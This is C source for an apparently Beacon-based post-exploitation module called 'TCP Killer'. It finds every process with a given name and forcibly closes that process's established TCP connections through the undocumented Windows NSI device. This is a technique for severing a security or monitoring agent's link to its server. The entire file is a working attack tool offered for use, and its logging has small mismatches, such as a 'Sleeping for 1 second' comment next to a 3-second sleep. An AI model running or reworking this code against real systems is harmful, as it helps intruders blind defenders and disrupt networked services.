#include <windows.h>
#include <tlhelp32.h>
#include <iphlpapi.h>
#include "bofdefs.h"
#include "base.c"

// ---------------------------------------------
// Type Definitions
// ---------------------------------------------

typedef NTSTATUS (WINAPI* NtDeviceIoControlFile_t)(
    HANDLE, HANDLE, PVOID, PVOID,
    PVOID, ULONG, PVOID, ULONG, PVOID, ULONG);

typedef NTSTATUS (WINAPI* NtWaitForSingleObject_t)(
    HANDLE, BOOLEAN, PLARGE_INTEGER);

typedef ULONG (WINAPI* RtlNtStatusToDosError_t)(NTSTATUS);

typedef struct _NSI_SET_PARAMETERS_EX {
    PVOID Reserved0;
    PVOID Reserved1;
    PVOID ModuleId;
    DWORD IoCode;
    DWORD Unused1;
    DWORD Param1;
    DWORD Param2;
    PVOID InputBuffer;
    DWORD InputBufferSize;
    DWORD Unused2;
    PVOID MetricBuffer;
    DWORD MetricBufferSize;
    DWORD Unused3;
} NSI_SET_PARAMETERS_EX;

typedef struct _TcpKillParamsIPv4 {
    WORD  localAddrFamily;
    WORD  localPort;
    DWORD localAddr;
    BYTE  reserved1[20];
    WORD  remoteAddrFamily;
    WORD  remotePort;
    DWORD remoteAddr;
    BYTE  reserved2[20];
} TcpKillParamsIPv4;

// ---------------------------------------------
// Dynamic API Declarations
// ---------------------------------------------

// NTDLL APIs
DECLSPEC_IMPORT NTSTATUS WINAPI NTDLL$NtDeviceIoControlFile(
    HANDLE, HANDLE, PVOID, PVOID,
    PVOID, ULONG, PVOID, ULONG, PVOID, ULONG);

DECLSPEC_IMPORT NTSTATUS WINAPI NTDLL$NtWaitForSingleObject(
    HANDLE, BOOLEAN, PLARGE_INTEGER);

DECLSPEC_IMPORT ULONG WINAPI NTDLL$RtlNtStatusToDosError(NTSTATUS);

// Kernel32 APIs
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$CreateFileW(
    LPCWSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES,
    DWORD, DWORD, HANDLE);

DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$CreateEventW(
    LPSECURITY_ATTRIBUTES, BOOL, BOOL, LPCWSTR);

DECLSPEC_IMPORT BOOL WINAPI KERNEL32$CloseHandle(HANDLE);

DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$CreateToolhelp32Snapshot(DWORD, DWORD);

DECLSPEC_IMPORT BOOL WINAPI KERNEL32$Process32FirstW(HANDLE, LPPROCESSENTRY32W);

DECLSPEC_IMPORT BOOL WINAPI KERNEL32$Process32NextW(HANDLE, LPPROCESSENTRY32W);

DECLSPEC_IMPORT DWORD WINAPI KERNEL32$GetLastError(void);

DECLSPEC_IMPORT BOOL WINAPI KERNEL32$DeviceIoControl(
    HANDLE, DWORD, LPVOID, DWORD, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);

DECLSPEC_IMPORT VOID WINAPI KERNEL32$Sleep(DWORD);

// IPHLPAPI APIs
DECLSPEC_IMPORT DWORD WINAPI IPHLPAPI$GetTcpTable2(
    PMIB_TCPTABLE2, PULONG, BOOL);

// ---------------------------------------------
// Helper Functions
// ---------------------------------------------

// Custom implementation to replace ntohs
static inline WORD MyNtohs(WORD netshort) {
    return ((netshort & 0xFF00) >> 8) | ((netshort & 0x00FF) << 8);
}

// Custom implementation to replace inet_ntoa
static void IpToString(DWORD ip, char* buffer) {
    unsigned char* bytes = (unsigned char*)&ip;
    int pos = 0;
    int i, value;
    
    for (i = 0; i < 4; i++) {
        if (i > 0) buffer[pos++] = '.';
        
        value = bytes[i];
        if (value >= 100) {
            buffer[pos++] = '0' + (value / 100);
            value %= 100;
        }
        if (value >= 10 || bytes[i] >= 100) {
            buffer[pos++] = '0' + (value / 10);
            value %= 10;
        }
        buffer[pos++] = '0' + value;
    }
    
    buffer[pos] = '\0';
}

// Custom wide string comparison (case insensitive)
static int MyWcsicmp(const wchar_t* s1, const wchar_t* s2) {
    if (!s1 || !s2) return -1;
    
    while (*s1 && *s2) {
        wchar_t c1 = *s1;
        wchar_t c2 = *s2;
        
        // Convert to uppercase for comparison
        if (c1 >= L'a' && c1 <= L'z') c1 -= 32;
        if (c2 >= L'a' && c2 <= L'z') c2 -= 32;
        
        if (c1 != c2) {
            return (c1 < c2) ? -1 : 1;
        }
        s1++;
        s2++;
    }
    
    if (*s1) return 1;
    if (*s2) return -1;
    return 0;
}

// ---------------------------------------------
// Constants
// ---------------------------------------------

// TCP module ID for NSI
static BYTE NPI_MS_TCP_MODULEID[] = {
    0x18, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00,
    0x03, 0x4A, 0x00, 0xEB, 0x1A, 0x9B, 0xD4, 0x11,
    0x91, 0x23, 0x00, 0x50, 0x04, 0x77, 0x59, 0xBC
};

// ---------------------------------------------
// Core Functions
// ---------------------------------------------

HANDLE GetNsiDeviceHandle() {
    // BeaconPrintf(CALLBACK_OUTPUT, "[*] Opening NSI device...\n");
    
    HANDLE hDevice = KERNEL32$CreateFileW(
        L"\\\\.\\Nsi", 
        0, 
        FILE_SHARE_READ | FILE_SHARE_WRITE, 
        NULL, 
        OPEN_EXISTING, 
        FILE_ATTRIBUTE_NORMAL, 
        NULL
    );
    
    if (hDevice == INVALID_HANDLE_VALUE) {
        BeaconPrintf(CALLBACK_ERROR, "[!] Failed to open NSI device. Error: %lu\n", 
            KERNEL32$GetLastError());
    }
    // else {
    //     BeaconPrintf(CALLBACK_OUTPUT, "[+] NSI device opened successfully. Handle: 0x%p\n", hDevice);
    // }
    
    return hDevice;
}

ULONG NsiIoctl(
    HANDLE hDevice,
    DWORD dwIoControlCode,
    LPVOID lpInBuffer,
    DWORD nInBufferSize,
    LPVOID lpOutBuffer,
    LPDWORD lpBytesReturned,
    LPOVERLAPPED lpOverlapped
) {
    if (lpOverlapped) {
        if (!KERNEL32$DeviceIoControl(
            hDevice, dwIoControlCode, lpInBuffer, nInBufferSize,
            lpOutBuffer, *lpBytesReturned, lpBytesReturned, lpOverlapped)) {
            return KERNEL32$GetLastError();
        }
        return 0;
    }

    HANDLE hEvent = KERNEL32$CreateEventW(NULL, FALSE, FALSE, NULL);
    if (!hEvent) {
        BeaconPrintf(CALLBACK_ERROR, "[!] Failed to create event\n");
        return KERNEL32$GetLastError();
    }

    IO_STATUS_BLOCK ioStatus;
    MSVCRT$memset(&ioStatus, 0, sizeof(ioStatus));
    
    NTSTATUS status = NTDLL$NtDeviceIoControlFile(
        hDevice,
        hEvent,
        NULL, NULL,
        &ioStatus,
        dwIoControlCode,
        lpInBuffer,
        nInBufferSize,
        lpOutBuffer,
        *lpBytesReturned
    );

    if (status == STATUS_PENDING) {
        status = NTDLL$NtWaitForSingleObject(hEvent, FALSE, NULL);
        if (NT_SUCCESS(status)) {
            status = ioStatus.Status;
        }
    }

    KERNEL32$CloseHandle(hEvent);
    
    if (!NT_SUCCESS(status)) {
        DWORD error = NTDLL$RtlNtStatusToDosError(status);
        BeaconPrintf(CALLBACK_ERROR, "[!] NsiIoctl failed. NTSTATUS: 0x%08X, Error: %lu\n", 
            status, error);
        return error;
    }

    *lpBytesReturned = (DWORD)ioStatus.Information;
    return 0;
}

ULONG MyNsiSetAllParameters(
    HANDLE hDevice,
    DWORD a1,
    DWORD a2,
    PVOID pModuleId,
    DWORD dwIoCode,
    PVOID pInputBuffer,
    DWORD cbInputBuffer,
    PVOID pMetricBuffer,
    DWORD cbMetricBuffer
) {
    NSI_SET_PARAMETERS_EX params;
    DWORD cbReturned = sizeof(params);
    
    MSVCRT$memset(&params, 0, sizeof(params));
    params.ModuleId = pModuleId;
    params.IoCode = dwIoCode;
    params.Param1 = a1;
    params.Param2 = a2;
    params.InputBuffer = pInputBuffer;
    params.InputBufferSize = cbInputBuffer;
    params.MetricBuffer = pMetricBuffer;
    params.MetricBufferSize = cbMetricBuffer;

    // BeaconPrintf(CALLBACK_OUTPUT, "[*] Calling NsiSetAllParameters (IoCode: %d)\n", dwIoCode);

    return NsiIoctl(
        hDevice,
        0x120013,
        &params,
        sizeof(params),
        &params,
        &cbReturned,
        NULL
    );
}

DWORD MySetTcpEntry(HANDLE hDevice, MIB_TCPROW_OWNER_PID* pTcpRow) {
    TcpKillParamsIPv4 params;
    MSVCRT$memset(&params, 0, sizeof(params));
    
    params.localAddrFamily = AF_INET;
    params.localPort = (WORD)pTcpRow->dwLocalPort;
    params.localAddr = pTcpRow->dwLocalAddr;
    params.remoteAddrFamily = AF_INET;
    params.remotePort = (WORD)pTcpRow->dwRemotePort;
    params.remoteAddr = pTcpRow->dwRemoteAddr;

    // Debug output
    char localIp[16], remoteIp[16];
    IpToString(pTcpRow->dwLocalAddr, localIp);
    IpToString(pTcpRow->dwRemoteAddr, remoteIp);
    BeaconPrintf(CALLBACK_OUTPUT, "[*] Attempting to kill connection: %s:%d -> %s:%d\n",
        localIp, MyNtohs((WORD)pTcpRow->dwLocalPort),
        remoteIp, MyNtohs((WORD)pTcpRow->dwRemotePort));

    DWORD result = MyNsiSetAllParameters(
        hDevice,
        1, 2,
        (LPVOID)NPI_MS_TCP_MODULEID,
        16,
        &params, sizeof(params),
        NULL, 0
    );

    return result;
}

BOOL GetPidsByProcessName(const wchar_t* processName, DWORD* pids, int* count, int maxCount) {
    *count = 0;
    
    // BeaconPrintf(CALLBACK_OUTPUT, "[*] Creating process snapshot...\n");
    
    HANDLE snapshot = KERNEL32$CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) {
        BeaconPrintf(CALLBACK_ERROR, "[!] CreateToolhelp32Snapshot failed. Error: %lu\n", 
            KERNEL32$GetLastError());
        return FALSE;
    }

    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);
    
    if (!KERNEL32$Process32FirstW(snapshot, &pe)) {
        KERNEL32$CloseHandle(snapshot);
        BeaconPrintf(CALLBACK_ERROR, "[!] Process32FirstW failed. Error: %lu\n", 
            KERNEL32$GetLastError());
        return FALSE;
    }

    // BeaconPrintf(CALLBACK_OUTPUT, "[*] Searching for process: %S\n", processName);

    do {
        if (MyWcsicmp(processName, pe.szExeFile) == 0) {
            if (*count < maxCount) {
                pids[*count] = pe.th32ProcessID;
                (*count)++;
                // BeaconPrintf(CALLBACK_OUTPUT, "[+] Found process: %S (PID: %lu)\n", 
                //     pe.szExeFile, pe.th32ProcessID);
            }
        }
    } while (KERNEL32$Process32NextW(snapshot, &pe));

    KERNEL32$CloseHandle(snapshot);
    
    // BeaconPrintf(CALLBACK_OUTPUT, "[*] Total processes found: %d\n", *count);
    return TRUE;
}

void CloseTcpConnectionsByPid(HANDLE hDevice, DWORD pid) {
    DWORD size = 0;
    PMIB_TCPTABLE2 tcpTable = NULL;

    // BeaconPrintf(CALLBACK_OUTPUT, "[*] Getting TCP table size...\n");

    DWORD result = IPHLPAPI$GetTcpTable2(NULL, &size, TRUE);
    if (result != ERROR_INSUFFICIENT_BUFFER) {
        BeaconPrintf(CALLBACK_ERROR, "[!] Failed to query TCP table size. Error: %lu\n", result);
        return;
    }

    // BeaconPrintf(CALLBACK_OUTPUT, "[*] TCP table size: %lu bytes\n", size);

    tcpTable = (PMIB_TCPTABLE2)intAlloc(size);
    if (!tcpTable) {
        BeaconPrintf(CALLBACK_ERROR, "[!] Memory allocation failed for %lu bytes\n", size);
        return;
    }

    if (IPHLPAPI$GetTcpTable2(tcpTable, &size, TRUE) != NO_ERROR) {
        BeaconPrintf(CALLBACK_ERROR, "[!] Failed to get TCP table. Error: %lu\n", 
            KERNEL32$GetLastError());
        intFree(tcpTable);
        return;
    }

    // BeaconPrintf(CALLBACK_OUTPUT, "[*] TCP table entries: %lu\n", tcpTable->dwNumEntries);

    int closedCount = 0;
    int connectionCount = 0;
    
    for (DWORD i = 0; i < tcpTable->dwNumEntries; ++i) {
        MIB_TCPROW2* row = &tcpTable->table[i];
        
        if (row->dwOwningPid == pid) {
            connectionCount++;
            
            if (row->dwState == MIB_TCP_STATE_ESTAB) {
                BeaconPrintf(CALLBACK_OUTPUT, "[*] Found established connection for PID %lu\n", pid);
                
                DWORD result = MySetTcpEntry(hDevice, (MIB_TCPROW_OWNER_PID*)row);
                
                if (result == NO_ERROR) {
                    closedCount++;
                    
                    char localAddrStr[16];
                    char remoteAddrStr[16];
                    IpToString(row->dwLocalAddr, localAddrStr);
                    IpToString(row->dwRemoteAddr, remoteAddrStr);
                    
                    WORD localPort = MyNtohs((WORD)row->dwLocalPort);
                    WORD remotePort = MyNtohs((WORD)row->dwRemotePort);
                    
                    BeaconPrintf(CALLBACK_OUTPUT, 
                        "[+] Successfully closed TCP connection: %s:%d -> %s:%d\n",
                        localAddrStr, localPort,
                        remoteAddrStr, remotePort);
                } else {
                    BeaconPrintf(CALLBACK_ERROR, 
                        "[!] Failed to close connection. Error code: %lu\n", result);
                }
            }
        }
    }

    BeaconPrintf(CALLBACK_OUTPUT, 
        "[*] PID %lu: Total connections: %d, Established: %d, Closed: %d\n", 
        pid, connectionCount, closedCount, closedCount);

    intFree(tcpTable);
}

// ---------------------------------------------
// BOF Entry Point
// ---------------------------------------------

void go(char* args, int length) {
    // BeaconPrintf(CALLBACK_OUTPUT, "[*] TCP Killer BOF started\n");
    
    datap parser;
    BeaconDataParse(&parser, args, length);
    
    // Parse arguments
    wchar_t* processName = (wchar_t*)BeaconDataExtract(&parser, NULL);
    int killCount = BeaconDataInt(&parser);
    
    if (!processName || processName[0] == L'\0') {
        BeaconPrintf(CALLBACK_ERROR, "[!] No process name provided\n");
        return;
    }
    
    // Default kill count to 1 if not specified or invalid
    if (killCount <= 0) {
        killCount = 1;
    }
    
    BeaconPrintf(CALLBACK_OUTPUT, "[*] Configuration:\n");
    BeaconPrintf(CALLBACK_OUTPUT, "    Target process: %S\n", processName);
    BeaconPrintf(CALLBACK_OUTPUT, "    Kill iterations: %d\n", killCount);
    
    // Open NSI device once
    HANDLE hDevice = GetNsiDeviceHandle();
    if (hDevice == INVALID_HANDLE_VALUE) {
        return;
    }
    
    // Process the kills
    for (int iteration = 0; iteration < killCount; iteration++) {
        // if (iteration > 0) {
        //     BeaconPrintf(CALLBACK_OUTPUT, "\n[*] ===== Kill iteration %d/%d =====\n", 
        //         iteration + 1, killCount);
        // }
        
        DWORD pids[100];
        int pidCount = 0;
        
        if (GetPidsByProcessName(processName, pids, &pidCount, 100)) {
            if (pidCount == 0) {
                BeaconPrintf(CALLBACK_OUTPUT, "[-] No processes found with name: %S\n", processName);
            } else {
                for (int i = 0; i < pidCount; i++) {
                    BeaconPrintf(CALLBACK_OUTPUT, "\n[*] Processing PID: %lu\n", pids[i]);
                    CloseTcpConnectionsByPid(hDevice, pids[i]);
                }
            }
        }
        
        // Sleep between iterations if not the last one
        if (iteration < killCount - 1 && killCount > 1) {
            // BeaconPrintf(CALLBACK_OUTPUT, "[*] Sleeping for 1 second before next iteration...\n");
            KERNEL32$Sleep(3000);
        }
    }
    
    // Cleanup
    KERNEL32$CloseHandle(hDevice);
    
    BeaconPrintf(CALLBACK_OUTPUT, "\n[+] TCP connection killer completed successfully\n");
}
